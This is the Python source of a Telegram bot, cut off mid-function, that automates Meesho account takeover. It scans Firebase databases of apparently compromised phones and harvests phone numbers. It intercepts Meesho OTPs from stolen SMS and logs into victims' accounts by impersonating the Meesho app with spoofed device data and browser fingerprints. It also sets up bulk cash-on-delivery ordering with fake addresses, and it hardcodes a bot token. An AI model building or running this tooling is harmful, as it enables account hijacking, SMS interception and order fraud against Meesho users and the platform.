#!/usr/bin/env python3
"""Meesho Multi-Tool Bot — Generator + JSON Fixer (COD Runner) — single file."""
import json, sys, uuid, time, base64, secrets, os, re, io, zipfile, asyncio
import logging, random, traceback, sqlite3
from datetime import datetime, timezone
from collections import Counter, defaultdict
from typing import Any, Optional, Dict, List, Set, Tuple
from concurrent.futures import ThreadPoolExecutor

import requests
from curl_cffi import requests as cffi_requests
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
import aiohttp

try:
    import orjson as _fast_json
except ImportError:
    _fast_json = None

from aiogram import Bot, Dispatcher, F, types
from aiogram.enums import ParseMode
from aiogram.client.default import DefaultBotProperties
from aiogram.filters import CommandStart, Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.types import (
    InlineKeyboardMarkup, InlineKeyboardButton, BufferedInputFile, FSInputFile,
)

requests.packages.urllib3.disable_warnings()

# ============================================================
# CONFIG
# ============================================================
BOT_TOKEN = os.getenv("BOT_TOKEN", "9080359229:AAHwGCwXAcYyck1PAr3UuBwKF5HXEBi9pV8")
ADMIN_IDS = [int(x) for x in os.getenv("ADMIN_IDS", "7878108717").split(",") if x.strip().isdigit()]
BOT_VERSION = "3.0 Merged"

DB_PATH         = "meesho_data.db"
FB_LIST_FILE    = "firebase_list.json"
USER_DB_FILE    = "meesho_users.json"
ADMINS_FILE     = "admins.json"
FORCE_SUB_FILE  = "force_sub.json"
FORCE_FB_FILE   = "force_fb_channel.json"
COD_CONFIG_FILE = "cod_config.json"
COD_RESULTS_DIR = "cod_results"
OFFER_FILE      = "offer.json"
REFER_FILE      = "refer_link.json"
TXT_TEMP_DIR    = "txt_queue"
for _d in (COD_RESULTS_DIR, TXT_TEMP_DIR):
    os.makedirs(_d, exist_ok=True)

logging.basicConfig(level=logging.INFO,
                    format="%(asctime)s | %(levelname)s | %(name)s | %(message)s")
logger = logging.getLogger(__name__)

# ---- Meesho / OTPLESS ----
MEESHO_API  = "https://prod.meeshoapi.com/api"
MEESHO_AUTH = "32c4d8137cn9eb493a1921f203173080"
ANON_XO = ("eyJ0eXBlIjoiY29tcG9zaXRlIn0=.eyJqd3QiOiJleUpoYkdjaU9pSklVekkxTmlJc0ltaDBkSEJ6"
           "T2k4dmJXVmxjMmh2TG1OdmJTOXBjMjlmWTI5MWJuUnllVjlqYjJSbElqb2lTVTRpTENKb2RIUndjem92"
           "TDIxbFpYTm9ieTVqYjIwdmRtVnljMmx2YmlJNklqRWlMQ0owZVhBaU9pSktWMVFpZlEuZXlKbGVIQWlP"
           "akU1TkRVek16STVOemdzSW1oMGRIQnpPaTh2YldWbGMyaHZMbU52YlM5aGJtOXVlVzF2ZFhOZmRYTmxj"
           "bDlwWkNJNkltTTVZbUk0WVRVekxUSXhaVE10TkRkallTMWlOamMwTFdGalpURXpOekZtWVRVM01TSXNJ"
           "bWgwZEhCek9pOHZiV1ZsYzJodkxtTnZiUzlwYm5OMFlXNWpaVjlwWkNJNkltUTNNVGc1TW1OaFlUZ3la"
           "alE1TlRFNVpqUmhNek5oTUdVd1lqZzNaamN3SWl3aWFXRjBJam94TnpnM05qVXlPVGM0ZlEuLUN6TXkt"
           "TEJ2VHpGV042VlROMDNKdzItLXhiX0lqSU9VZmpJRTk4eWlQUSIsInhvIjoiIn0=")
MEESHO_RSA_PUBKEY_B64 = ("MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAslmrLKGRzVnAtii3o89yI33FXZoRfBJ"
                         "V89PaCTp9Mxu7FgAaAOtaOnB2xWGG2a6Rz6zRzKPilRdAsm5oBW8mm8Uzvt7mbf7c7pjfBrjNdnKji"
                         "/9/zM3fpjh364/GwG3OpyYngD49i09ySljA7Elh97Pp+QJH2z25Xv2eRSHJPizgQ8TE1bJkP9fd9J"
                         "cfpGFyeEJX1bUIbgRlfED2TpJKGeaEfZ9no5+i/rgCaIRO9t86UqgeVJyCyJLnUkrU/ARPj9q/Aij"
                         "JV9kvyPT137UQLO+Cl6nZYOglqGcPnRbGiW6WM7imkSxR2XBn6N4ojf49nJOwnN826hkdH5JaPJ1p"
                         "AQIDAQAB")
OTPLESS_APP_ID        = "XN07RN1IQC548C9YK5I4"
OTPLESS_PACKAGE       = "com.meesho.supply"
OTPLESS_LOGIN_URI     = "otpless.xn07rn1iqc548c9yk5i4://otpless"
OTPLESS_OTP_HASH      = "oBcOM6bXKNc"
OTPLESS_APP_SIGNATURE = "oBcOM6bXKNcqouiPFcR1ur60Z6myTuVIDNSNWuKOlzU"
OTPLESS_UA            = "okhttp/4.9.0"
OTPLESS_ORIGIN        = "https://otpless.com"
DEVICE_INFO = {"platform":"android","vendor":"motorola","browser":"","connection":"",
               "language":"en-IN","cookieEnabled":"","screenWidth":1080,"screenHeight":2225,
               "userAgent":"Dalvik/2.1.0 (Linux; U; Android 12; moto g(60) Build/S2RI32.32-20-9-9-2) otplesssdk",
               "timezoneOffset":330,"cpuArchitecture":"aarch64"}
KEY_CHARSET = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789!@#$%^&*()-_=+"

# ---- Firebase ----
FIREBASE_KEY = ""
OTP_TIMEOUT_SECONDS = 30
OTP_POLL_INTERVAL = 3
FB_REQUEST_TIMEOUT = 15
FB_RETRY_MAX = 2
FB_RETRY_BACKOFF = 1.5
FB_DEEP_SCAN_MAX_BYTES = 6 * 1024 * 1024
FB_CLIENTS_MAX_BYTES = 4 * 1024 * 1024
FB_MESSAGES_PER_CLIENT_LIMIT = 100
MAX_WORKERS_PER_USER = 3

_PHONE_PATTERNS = [
    re.compile(r'\b(?:\+91|91|0)?([6-9]\d{9})\b'),
    re.compile(r'\b(?:phone|mobile|number|no\.?|num)[\s:\-]*([6-9]\d{9})\b', re.IGNORECASE),
    re.compile(r'[^0-9]([6-9]\d{9})[^0-9]'),
    re.compile(r'(?:Jio|JIO|Airtel|AIRTEL|Vi|VI|Vodafone|BSNL|JioFiber|SIM)\s+(?:Number|No\.?|Num)?\s*[:\-]?\s*([6-9][0-9]{9})', re.IGNORECASE),
    re.compile(r'(?:your\s+)?(?:mobile|mob\.?|phone|contact|calling|whatsapp)\s+(?:no\.?|number|num)?\s*[:\-]\s*(?:\+?91[-\s]?)([6-9][0-9]{9})', re.IGNORECASE),
    re.compile(r'(?:Number|No\.?|Mob|Phone)\s*[:\-]\s*([6-9][0-9]{9})', re.IGNORECASE),
    re.compile(r'(\+91[-\s]?[6-9][0-9]{9})'),
    re.compile(r'(?:\b91)([6-9][0-9]{9})\b'),
    re.compile(r'(?:^|\s|:)([6-9][0-9]{9})(?:\s|$|\.)'),
    re.compile(r'\b([6-9]\d{4}\s?\d{5})\b'),
]
MEESHO_OTP_PATTERNS = [
    r'\b(\d{6})\b', r'OTP[:\s]*(\d{6})', r'verification code[:\s]*(\d{6})',
    r'(\d{6})\s+is your OTP', r'your OTP is (\d{6})', r'login code[:\s]*(\d{6})',
    r'(\d{6})\s+is your verification code', r'Use (\d{6}) to verify',
    r'Here is your OTP[:\s]*(\d{6})', r'OTP for Meesho[:\s]*(\d{6})', r'Meesho[:\s]*(\d{6})',
]

# ---- COD engine constants ----
COD_APP_URL      = "https://prod.meeshoapi.com"
COD_BFF_URL      = "https://checkout-webviews.meesho.com"
COD_USER_AGENT   = "okhttp/4.9.0"
COD_APP_VERSIONS = [
    {"version": "29.6", "code": "870", "sdk": "31"},
    {"version": "31.0", "code": "870", "sdk": "36"},
    {"version": "29.1", "code": "858", "sdk": "36"},
]
COD_DEFAULT_ADDR = {"name": "Rahul Sharma", "mobile": "9876543210",
                    "alternative_mobile": None, "address_line_1": "House 12, Main Road",
                    "address_line_2": "Near Bus Stand", "landmark": "", "city": "Pune",
                    "state": "Maharashtra", "pin": "400001", "address_type": "Home",
                    "country_id": 1}
COD_PER_JOB_WORKERS  = 16
COD_GLOBAL_MAX       = 32
COD_REQUEST_TIMEOUT  = 25
COD_WAF_RETRIES      = 3
COD_CART_LOC_RETRIES = 2
COD_NB_MAX_TRIES     = 2
COD_ACCOUNT_RETRIES  = 1
COD_FOD_WAIT_STEPS   = 3
COD_FOD_WAIT_SECONDS = 2
COD_TRANSIENT        = (0, 403, 429, 500, 502, 503, 504)
COD_WAF              = (403, 429)
_COD_EXECUTOR        = ThreadPoolExecutor(max_workers=COD_GLOBAL_MAX, thread_name_prefix="cod")
_COD_GLOBAL_SEM: Optional[asyncio.Semaphore] = None

# ============================================================
# FILE HELPERS
# ============================================================
def _load_j(p, d):
    try:
        if os.path.exists(p):
            with open(p, "r", encoding="utf-8") as f: return json.load(f)
    except Exception: pass
    return d

def _save_j(p, d):
    try:
        with open(p, "w", encoding="utf-8") as f:
            json.dump(d, f, indent=2, ensure_ascii=False)
    except Exception as e: logger.error(f"_save_j {p}: {e}")

def admins_load():
    base = list(ADMIN_IDS)
    extra = [int(x) for x in _load_j(ADMINS_FILE, []) if str(x).isdigit()]
    return list(dict.fromkeys(base + extra))

def admins_add(uid):
    cur = _load_j(ADMINS_FILE, [])
    if uid in admins_load(): return False
    cur.append(uid); _save_j(ADMINS_FILE, cur); return True

def admins_remove(uid):
    if uid in ADMIN_IDS: return False
    cur = _load_j(ADMINS_FILE, [])
    if uid in cur: cur.remove(uid); _save_j(ADMINS_FILE, cur); return True
    return False

def force_sub_load(): return _load_j(FORCE_SUB_FILE, {"channel": "", "enabled": False})
def force_sub_save(d): _save_j(FORCE_SUB_FILE, d)
def force_fb_load():  return _load_j(FORCE_FB_FILE, {"channel": "", "enabled": False})
def force_fb_save(d): _save_j(FORCE_FB_FILE, d)

def cod_config_load():
    return _load_j(COD_CONFIG_FILE, {"product_id": None, "address": dict(COD_DEFAULT_ADDR)})
def cod_config_save(d): _save_j(COD_CONFIG_FILE, d)

def offer_load(): return (_load_j(OFFER_FILE, {}).get("offer") or "").strip()
def offer_save(t): _save_j(OFFER_FILE, {"offer": (t or "").strip()})
def offer_display(): 
    v = offer_load(); return f"🔒 <code>{v}</code>" if v else "<i>not set</i>"
OFFER_WAITING = {"on": False}
def offer_threshold():
    m = re.search(r"\d+(?:\.\d+)?", offer_load() or "")
    return float(m.group()) if m else None

def refer_load(): return (_load_j(REFER_FILE, {}).get("refer_link") or "").strip()
def refer_save(t): _save_j(REFER_FILE, {"refer_link": (t or "").strip()})
def refer_display():
    v = refer_load(); return f"🔗 <code>{v}</code>" if v else "<i>not set</i>"
def refer_code(link):
    link = (link or "").strip()
    if not link: return ""
    m = re.search(r"(?:referr?al_code|refer_code|ref|code|invite_code)=([A-Za-z0-9_-]+)", link)
    if m: return m.group(1)
    m = re.search(r"/(?:invite|refer|r|referral)/([A-Za-z0-9_-]+)", link)
    if m: return m.group(1)
    return link if re.fullmatch(r"[A-Za-z0-9_-]{4,40}", link) else ""

def load_users():
    try:
        if os.path.exists(USER_DB_FILE):
            with open(USER_DB_FILE, 'r') as f: return set(json.load(f))
    except Exception: pass
    return set()

def save_users(users):
    try:
        with open(USER_DB_FILE, 'w') as f: json.dump(list(users), f)
    except Exception: pass

USER_DB = load_users()
def add_user(uid):
    if uid not in USER_DB: USER_DB.add(uid); save_users(USER_DB)

# ============================================================
# SQLITE
# ============================================================
def _db():
    c = sqlite3.connect(DB_PATH); c.row_factory = sqlite3.Row; return c

def db_init():
    with _db() as c:
        c.execute("""CREATE TABLE IF NOT EXISTS numbers(
            id INTEGER PRIMARY KEY AUTOINCREMENT, phone TEXT NOT NULL,
            firebase_source TEXT, device_name TEXT, otp TEXT, user_id TEXT,
            is_new INTEGER DEFAULT 0, json_blob TEXT NOT NULL, created_at INTEGER NOT NULL,
            owner_tg INTEGER, status TEXT DEFAULT 'saved')""")
        c.execute("CREATE INDEX IF NOT EXISTS idx_phone ON numbers(phone)")
        c.execute("CREATE INDEX IF NOT EXISTS idx_fb ON numbers(firebase_source)")
        c.commit()

def db_insert(phone, fb_source, device_name, otp, user_id, is_new, blob, owner_tg, status='saved'):
    with _db() as c:
        c.execute("INSERT INTO numbers(phone,firebase_source,device_name,otp,user_id,is_new,json_blob,created_at,owner_tg,status) VALUES(?,?,?,?,?,?,?,?,?,?)",
                  (phone, fb_source, device_name, otp, str(user_id or ""), 1 if is_new else 0,
                   json.dumps(blob, ensure_ascii=False), int(time.time()), owner_tg, status))
        c.commit()

def db_count():
    with _db() as c: return c.execute("SELECT COUNT(*) FROM numbers").fetchone()[0]

def db_list(offset=0, limit=10, search=None):
    with _db() as c:
        if search:
            rows = c.execute("SELECT id,phone,firebase_source,created_at,is_new FROM numbers WHERE phone LIKE ? ORDER BY id DESC LIMIT ? OFFSET ?",
                             (f"%{search}%", limit, offset)).fetchall()
            total = c.execute("SELECT COUNT(*) FROM numbers WHERE phone LIKE ?", (f"%{search}%",)).fetchone()[0]
        else:
            rows = c.execute("SELECT id,phone,firebase_source,created_at,is_new FROM numbers ORDER BY id DESC LIMIT ? OFFSET ?",
                             (limit, offset)).fetchall()
            total = db_count()
        return rows, total

def db_get(nid):
    with _db() as c: return c.execute("SELECT * FROM numbers WHERE id=?", (nid,)).fetchone()

def db_delete(nid):
    with _db() as c: c.execute("DELETE FROM numbers WHERE id=?", (nid,)); c.commit()

def db_all_blobs(filter_new=None):
    with _db() as c:
        if filter_new is True:
            return c.execute("SELECT phone,json_blob,is_new FROM numbers WHERE is_new=1 ORDER BY id DESC").fetchall()
        if filter_new is False:
            return c.execute("SELECT phone,json_blob,is_new FROM numbers WHERE is_new=0 ORDER BY id DESC").fetchall()
        return c.execute("SELECT phone,json_blob,is_new FROM numbers ORDER BY id DESC").fetchall()

def db_phone_exists(phone):
    with _db() as c:
        row = c.execute("SELECT 1 FROM numbers WHERE phone=? AND COALESCE(status,'saved')='saved' LIMIT 1", (phone,)).fetchone()
        return row is not None

# ============================================================
# FIREBASE LIST
# ============================================================
def fb_list_load():  return _load_j(FB_LIST_FILE, [])
def fb_list_save(d): _save_j(FB_LIST_FILE, d)
def fb_list_add(url):
    d = fb_list_load()
    if any(x["url"] == url for x in d): return False
    d.append({"url": url, "enabled": True, "added_at": int(time.time())}); fb_list_save(d); return True
def fb_list_toggle(i):
    d = fb_list_load()
    if 0 <= i < len(d): d[i]["enabled"] = not d[i].get("enabled", True); fb_list_save(d)
def fb_list_remove(i):
    d = fb_list_load()
    if 0 <= i < len(d): d.pop(i); fb_list_save(d)
def fb_list_clear_all(): fb_list_save([])

# ============================================================
# FIREBASE HELPERS
# ============================================================
def normalize_fb_url(url):
    try:
        if not url or not isinstance(url, str): return None
        u = url.strip()
        if "?s=" in u:
            try:
                s = u.split("?s=")[1].split("&")[0]; s += "=" * ((4 - len(s) % 4) % 4)
                dec = base64.b64decode(s).decode("utf-8", errors="ignore")
                if dec.startswith("{"):
                    j = json.loads(dec); u = j.get("url") or j.get("firebase") or u
                else: u = dec.split("|")[0].strip()
            except Exception: return None
        if not u.startswith("http"): return None
        if "firebaseio.com" not in u and "firebasedatabase.app" not in u: return None
        u = u.strip().rstrip("/")
        while u.endswith(".json"): u = u[:-5].rstrip("/")
        return u
    except Exception: return None

def fb_short_name(url):
    try: return url.split("://", 1)[-1].split(".", 1)[0]
    except Exception: return url[:20]

def build_fb_endpoint(base_url, path="", query=""):
    base = base_url.strip().rstrip("/")
    p = (path or "").strip().strip("/"); q = (query or "").strip().lstrip("?")
    url = f"{base}/.json" if not p else f"{base}/{p}/.json"
    if q: url += f"?{q}"
    return url

class FBStatus:
    SUCCESS = "SUCCESS"; ACCESS_DENIED = "ACCESS_DENIED"; NOT_FOUND = "NOT_FOUND"
    TIMEOUT = "TIMEOUT"; CONNECTION_ERROR = "CONNECTION_ERROR"; INVALID_JSON = "INVALID_JSON"
    EMPTY_DATA = "EMPTY_DATA"; INVALID_STRUCTURE = "INVALID_STRUCTURE"
    HTTP_ERROR = "HTTP_ERROR"; TOO_LARGE = "TOO_LARGE"; OTHER_ERROR = "OTHER_ERROR"

async def fb_get_json(session, url, *, timeout=FB_REQUEST_TIMEOUT,
                      max_bytes=FB_DEEP_SCAN_MAX_BYTES, retries=FB_RETRY_MAX):
    started = time.time(); last_err = ""; attempt = 0
    while attempt <= retries:
        attempt += 1
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=timeout)) as resp:
                status = resp.status
                if status == 413: return None, FBStatus.TOO_LARGE, "HTTP 413", time.time() - started
                cl = resp.headers.get("Content-Length")
                if cl and cl.isdigit() and int(cl) > max_bytes:
                    return None, FBStatus.TOO_LARGE, f"CL {cl}", time.time() - started
                body = b""
                async for chunk in resp.content.iter_chunked(8192):
                    body += chunk
                    if len(body) > max_bytes:
                        return None, FBStatus.TOO_LARGE, "response too large", time.time() - started
                text = body.decode("utf-8", errors="ignore").strip()
                if status in (401, 403): return None, FBStatus.ACCESS_DENIED, f"HTTP {status}", time.time() - started
                if status == 404: return None, FBStatus.NOT_FOUND, "HTTP 404", time.time() - started
                if status in (408, 504):
                    last_err = f"HTTP {status}"
                    if attempt <= retries: await asyncio.sleep(FB_RETRY_BACKOFF ** attempt); continue
                    return None, FBStatus.TIMEOUT, last_err, time.time() - started
                if status == 429 or 500 <= status < 600:
                    last_err = f"HTTP {status}"
                    if attempt <= retries: await asyncio.sleep(FB_RETRY_BACKOFF ** attempt); continue
                    return None, FBStatus.HTTP_ERROR, last_err, time.time() - started
                if status >= 400: return None, FBStatus.HTTP_ERROR, f"HTTP {status}", time.time() - started
                if not text or text == "null": return None, FBStatus.EMPTY_DATA, "empty", time.time() - started
                try: data = json.loads(text)
                except json.JSONDecodeError as e: return None, FBStatus.INVALID_JSON, f"json: {e}", time.time() - started
                if data is None: return None, FBStatus.EMPTY_DATA, "null", time.time() - started
                return data, FBStatus.SUCCESS, "", time.time() - started
        except asyncio.TimeoutError:
            last_err = "timeout"
            if attempt <= retries: await asyncio.sleep(FB_RETRY_BACKOFF ** attempt); continue
            return None, FBStatus.TIMEOUT, last_err, time.time() - started
        except aiohttp.ClientConnectorError as e:
            return None, FBStatus.CONNECTION_ERROR, str(e), time.time() - started
        except aiohttp.ClientError as e:
            last_err = str(e)
            if attempt <= retries: await asyncio.sleep(FB_RETRY_BACKOFF ** attempt); continue
            return None, FBStatus.CONNECTION_ERROR, last_err, time.time() - started
        except Exception as e:
            return None, FBStatus.OTHER_ERROR, str(e), time.time() - started
    return None, FBStatus.OTHER_ERROR, last_err or "retries", time.time() - started

def _is_online(info):
    if not isinstance(info, dict): return False
    st = info.get("status")
    if st is True or st == 1: return True
    if isinstance(st, str) and st.strip().lower() in ("true","online","1","active","yes"): return True
    return info.get("active") is True or info.get("isOnline") is True or info.get("online") is True

def _get_device_name(info, cid):
    if not isinstance(info, dict): return cid
    for k in ("modelName","model","deviceName"):
        v = info.get(k)
        if v and str(v).strip() and str(v) != "-": return str(v).strip()
    return cid

def _get_mob_nos(info):
    phones = []
    if not isinstance(info, dict): return phones
    fields = [info.get("mobNo"), info.get("mob_no"), info.get("mobile"), info.get("phoneNumber"),
              info.get("phone"), info.get("altPhone"), info.get("number"), info.get("contact"),
              info.get("mobile_number"), info.get("mobileNo"), info.get("mobileNumber"),
              info.get("msisdn"), info.get("sim1"), info.get("sim2"),
              info.get("sim1Number"), info.get("sim2Number")]
    for key in ("sim_info","simInfo","sims"):
        node = info.get(key)
        if isinstance(node, list):
            for it in node:
                if isinstance(it, dict):
                    for k in ("number","phone","mobile","msisdn"):
                        if it.get(k): fields.append(it.get(k))
    for raw in fields:
        if raw:
            d = re.sub(r"\D", "", str(raw))
            if len(d) == 12 and d.startswith("91"): d = d[2:]
            elif len(d) == 11 and d.startswith("0"): d = d[1:]
            if len(d) == 10 and d[0] in "6789" and d not in phones: phones.append(d)
    return phones

def extract_phones_from_messages(msgs):
    found = []
    if not isinstance(msgs, dict): return found
    for msg in msgs.values():
        if not isinstance(msg, dict): continue
        text = str(msg.get("body") or msg.get("message") or msg.get("text") or "")
        for pat in _PHONE_PATTERNS:
            for num in pat.findall(text):
                d = re.sub(r'[^0-9]', '', num)
                if len(d) == 10 and d[0] in '6789' and d not in found: found.append(d)
                elif len(d) == 12 and d.startswith('91') and d[2] in '6789' and d[2:] not in found: found.append(d[2:])
    return found

def extract_otp_from_messages(msgs, trigger_ms):
    if not isinstance(msgs, dict): return None
    for mid in reversed(list(msgs.keys())):
        md = msgs[mid]
        if not isinstance(md, dict): continue
        try:
            if int(mid) < (trigger_ms - 600000): continue
        except ValueError: pass
        body = str(md.get("body") or md.get("message") or md.get("text") or "")
        sender = str(md.get("sender", "")).upper(); bu = body.upper()
        is_meesho = ("MEESHO" in sender or "MEESHO" in bu or "MESHO" in sender or "MESHO" in bu
                     or "MSHOAP" in sender or "MSH" in sender)
        if not is_meesho: continue
        for pat in MEESHO_OTP_PATTERNS:
            m = re.search(pat, body, re.IGNORECASE)
            if m and len(m.group(1)) == 6 and m.group(1).isdigit(): return m.group(1)
        m = re.search(r'\b(\d{6})\b', body)
        if m: return m.group(1)
    return None

async def fetch_online_devices(fb_url):
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    try:
        clients_data = None; messages_node = {}
        data, status, _, _ = await fb_get_json(session, build_fb_endpoint(fb_url, ""))
        if status == FBStatus.SUCCESS and isinstance(data, dict):
            cn = data.get("clients") if isinstance(data.get("clients"), dict) else data.get("devices")
            messages_node = data.get("messages") if isinstance(data.get("messages"), dict) else {}
            if isinstance(cn, dict): clients_data = cn
        if clients_data is None:
            c_data, c_status, _, _ = await fb_get_json(session, build_fb_endpoint(fb_url, "clients"), max_bytes=FB_CLIENTS_MAX_BYTES)
            if c_status == FBStatus.SUCCESS and isinstance(c_data, dict): clients_data = c_data
            else: return {}
        if not clients_data: return {}
        online = [(cid, info) for cid, info in clients_data.items()
                  if isinstance(info, dict) and _is_online(info)]
        async def _proc(cid, info):
            name = _get_device_name(info, cid); phones = _get_mob_nos(info); msgs = {}
            m_data = messages_node.get(cid) if isinstance(messages_node, dict) else None
            if not isinstance(m_data, dict):
                q = f'orderBy="$key"&limitToLast={FB_MESSAGES_PER_CLIENT_LIMIT}'
                if FIREBASE_KEY: q += f'&auth={FIREBASE_KEY}'
                fetched, m_st, _, _ = await fb_get_json(session, build_fb_endpoint(fb_url, f"messages/{cid}", query=q),
                                                      max_bytes=FB_CLIENTS_MAX_BYTES, retries=1)
                if m_st == FBStatus.SUCCESS and isinstance(fetched, dict): m_data = fetched
            if isinstance(m_data, dict) and m_data:
                msgs = m_data
                for mp in extract_phones_from_messages(m_data):
                    if mp not in phones: phones.append(mp)
            if not phones:
                q2 = 'orderBy="$key"&limitToLast=200'
                if FIREBASE_KEY: q2 += f'&auth={FIREBASE_KEY}'
                fetched2, m_st2, _, _ = await fb_get_json(session, build_fb_endpoint(fb_url, f"messages/{cid}", query=q2),
                                                        max_bytes=FB_CLIENTS_MAX_BYTES, retries=1)
                if m_st2 == FBStatus.SUCCESS and isinstance(fetched2, dict) and fetched2:
                    msgs = fetched2
                    for mp in extract_phones_from_messages(fetched2):
                        if mp not in phones: phones.append(mp)
            return cid, {"data": info, "phones": phones, "name": name, "messages": msgs}
        sem = asyncio.Semaphore(20)
        async def _bound(cid, info):
            async with sem: return await _proc(cid, info)
        results = await asyncio.gather(*[_bound(c, i) for c, i in online], return_exceptions=True)
        out = {}
        for r in results:
            if isinstance(r, Exception) or r is None: continue
            cid, p = r; out[cid] = p
        return out
    finally:
        try: await session.close()
        except: pass

async def poll_meesho_otp(fb_url, device_id, trigger_ms, timeout=OTP_TIMEOUT_SECONDS, is_cancelled=None):
    start = time.time()
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    try:
        while time.time() - start < timeout:
            if is_cancelled and is_cancelled(): return None
            try:
                q = f'orderBy="$key"&limitToLast={FB_MESSAGES_PER_CLIENT_LIMIT}'
                if FIREBASE_KEY: q += f'&auth={FIREBASE_KEY}'
                data, status, _, _ = await fb_get_json(session, build_fb_endpoint(fb_url, f"messages/{device_id}", query=q),
                                                     retries=0, max_bytes=FB_CLIENTS_MAX_BYTES)
                if status == FBStatus.SUCCESS and isinstance(data, dict):
                    otp = extract_otp_from_messages(data, trigger_ms)
                    if otp: return otp
            except Exception as e: logger.error(f"poll: {e}")
            await asyncio.sleep(OTP_POLL_INTERVAL)
        return None
    finally:
        try: await session.close()
        except: pass

# ============================================================
# MEESHO OTP + LOGIN
# ============================================================
def _ts_id(): return f"{uuid.uuid4()}-{int(time.time()*1000)}"
def _gen_key(): return "".join(secrets.choice(KEY_CHARSET) for _ in range(16))
def _aes_gcm_encrypt(pt, key):
    iv = os.urandom(12); ct = AESGCM(key[:16].encode()).encrypt(iv, pt, None)
    return base64.b64encode(iv + ct).decode("ascii")
def _rsa_encrypt(data):
    pub = serialization.load_der_public_key(base64.b64decode(MEESHO_RSA_PUBKEY_B64))
    return base64.b64encode(pub.encrypt(data.encode(), padding.PKCS1v15())).decode("ascii")

def _build_intent_body(phone, ts_id, in_id):
    ga_id = str(uuid.uuid4())
    app_info = {"platform":"android","manufacturer":"motorola","androidVersion":"31",
                "packageName":OTPLESS_PACKAGE,"model":"moto g(60)","appSignature":OTPLESS_APP_SIGNATURE,
                "hasTelegram":"true","hasMiChat":"false","hasLine":"false","hasDiscord":"false",
                "hasSlack":"false","hasViber":"false","hasSignal":"false","hasBotim":"false",
                "hasTrueCaller":"false","hasWhatsapp":"false","sdkVersion":"1.3.3",
                "inId":in_id,"tsId":ts_id,"isSilentAuthSupported":"true","isWebAuthnSupported":"true",
                "isCellularDataEnabled":"false",
                "secureDetail":{"simDetail":{"currentTransportType":"WiFi","isSimInserted":"false"}}}
    dev_id = {"androidId":"aa5e8c37ca4077f7",
              "mediaId":"044507f8402972db73de4f938b76584c89336763bec73f4a9f97b3e36136862f",
              "gaid":ga_id}
    meta = json.dumps({"appInfo":json.dumps(app_info),"deviceInfo":json.dumps(DEVICE_INFO),
                       "deviceIdInfo":json.dumps(dev_id)})
    return {"selectedCountryCode":"+91","mobile":f"91{phone}","silentAuthEnabled":False,
            "hasWhatsapp":"false","deliveryChannel":"SMS","metadata":meta,"triggerWebauthn":False,
            "telephonyInfo":{"isMobileDataOn":False,"hasReadPhoneStatePermission":False,"all":[{}]},
            "clientMetaData":json.dumps({"tid":secrets.token_urlsafe(12)[:16]}),
            "asId":"","isViSnaWhitelisted":True,"isAirtelSnaWhitelisted":True,
            "isAutoIntent":True,"origin":"https://otpless.com","version":"V4",
            "tsId":ts_id,"inId":in_id,"deviceInfo":json.dumps(DEVICE_INFO),
            "loginUri":OTPLESS_LOGIN_URI,"appId":OTPLESS_APP_ID,"isHeadless":True,
            "packageName":OTPLESS_PACKAGE,"package":OTPLESS_PACKAGE,"otpHash":OTPLESS_OTP_HASH,
            "platform":"HEADLESS"}

def send_meesho_otp(phone):
    ts_id, in_id = _ts_id(), _ts_id()
    s = cffi_requests.Session(impersonate="chrome120")
    headers = {"user-agent": OTPLESS_UA}
    r = s.get("https://user-auth.otpless.app/v2/state",
              params={"origin":OTPLESS_ORIGIN,"version":"V3","tsId":ts_id,"inId":in_id,
                      "isHeadless":"true","platform":"android","isLoginPage":"false",
                      "packageName":OTPLESS_PACKAGE,"package":OTPLESS_PACKAGE,
                      "appId":OTPLESS_APP_ID,"loginUri":OTPLESS_LOGIN_URI,
                      "deviceInfo":json.dumps(DEVICE_INFO)}, headers=headers, timeout=15)
    state = (r.json() or {}).get("state")
    if not state: return {"ok": False, "error": "State failed"}
    ir = s.post(f"https://user-auth.otpless.app/v3/lp/user/transaction/intent/{state}",
                headers={**headers, "content-type":"application/json; charset=utf-8"},
                json=_build_intent_body(phone, ts_id, in_id), timeout=15)
    data = ir.json() or {}
    leap = data.get("quantumLeap") or {}
    if not leap.get("uid") or not leap.get("channelAuthToken"):
        return {"ok": False, "error": f"OTP rejected: {json.dumps(data)[:200]}"}
    return {"ok": True, "session": {"state":state,"uid":leap["uid"],"token":leap["channelAuthToken"],
                                    "as_id":leap.get("asId",""),"ts_id":ts_id,"in_id":in_id,
                                    "instance_id":uuid.uuid4().hex}}

def verify_meesho_otp(phone, otp, session):
    otp_h = {"user-agent": OTPLESS_UA, "content-type": "application/json; charset=utf-8"}
    otp_b = {"selectedCountryCode":"91","mobile":phone,"otp":otp,"value":f"91{phone}",
             "isOTPAutoRead":"false","uid":session["uid"],"token":session["token"],
             "asId":session["as_id"],"origin":OTPLESS_ORIGIN,"version":"V4",
             "tsId":session["ts_id"],"inId":session["in_id"],
             "deviceInfo":json.dumps(DEVICE_INFO, separators=(",",":")),
             "loginUri":OTPLESS_LOGIN_URI,"appId":OTPLESS_APP_ID,"isHeadless":True,
             "packageName":OTPLESS_PACKAGE,"package":OTPLESS_PACKAGE,"otpHash":OTPLESS_OTP_HASH,
             "platform":"HEADLESS"}
    http = cffi_requests.Session(impersonate="chrome120")
    vr = http.post(f"https://user-auth.otpless.app/v3/lp/user/transaction/otp/{session['state']}",
                   headers=otp_h, json=otp_b, timeout=20)
    data = vr.json() or {}
    one_tap = data.get("oneTap") or {}
    token = one_tap.get("token")
    id_token = (one_tap.get("merchantUserInfo") or {}).get("idToken")
    if not token or not id_token:
        st = (data.get("authDetail") or {}).get("status", "FAILED")
        return {"ok": False, "error": f"OTP verify failed ({st})"}
    key = _gen_key()
    fodc = session.get("fod") or {}
    app_sid = fodc.get("app_session_id") or uuid.uuid4().hex
    ga_id = fodc.get("ga_id") or str(uuid.uuid4())
    login_xo = fodc.get("xo") or ANON_XO
    body = {"login_type":"otpless",
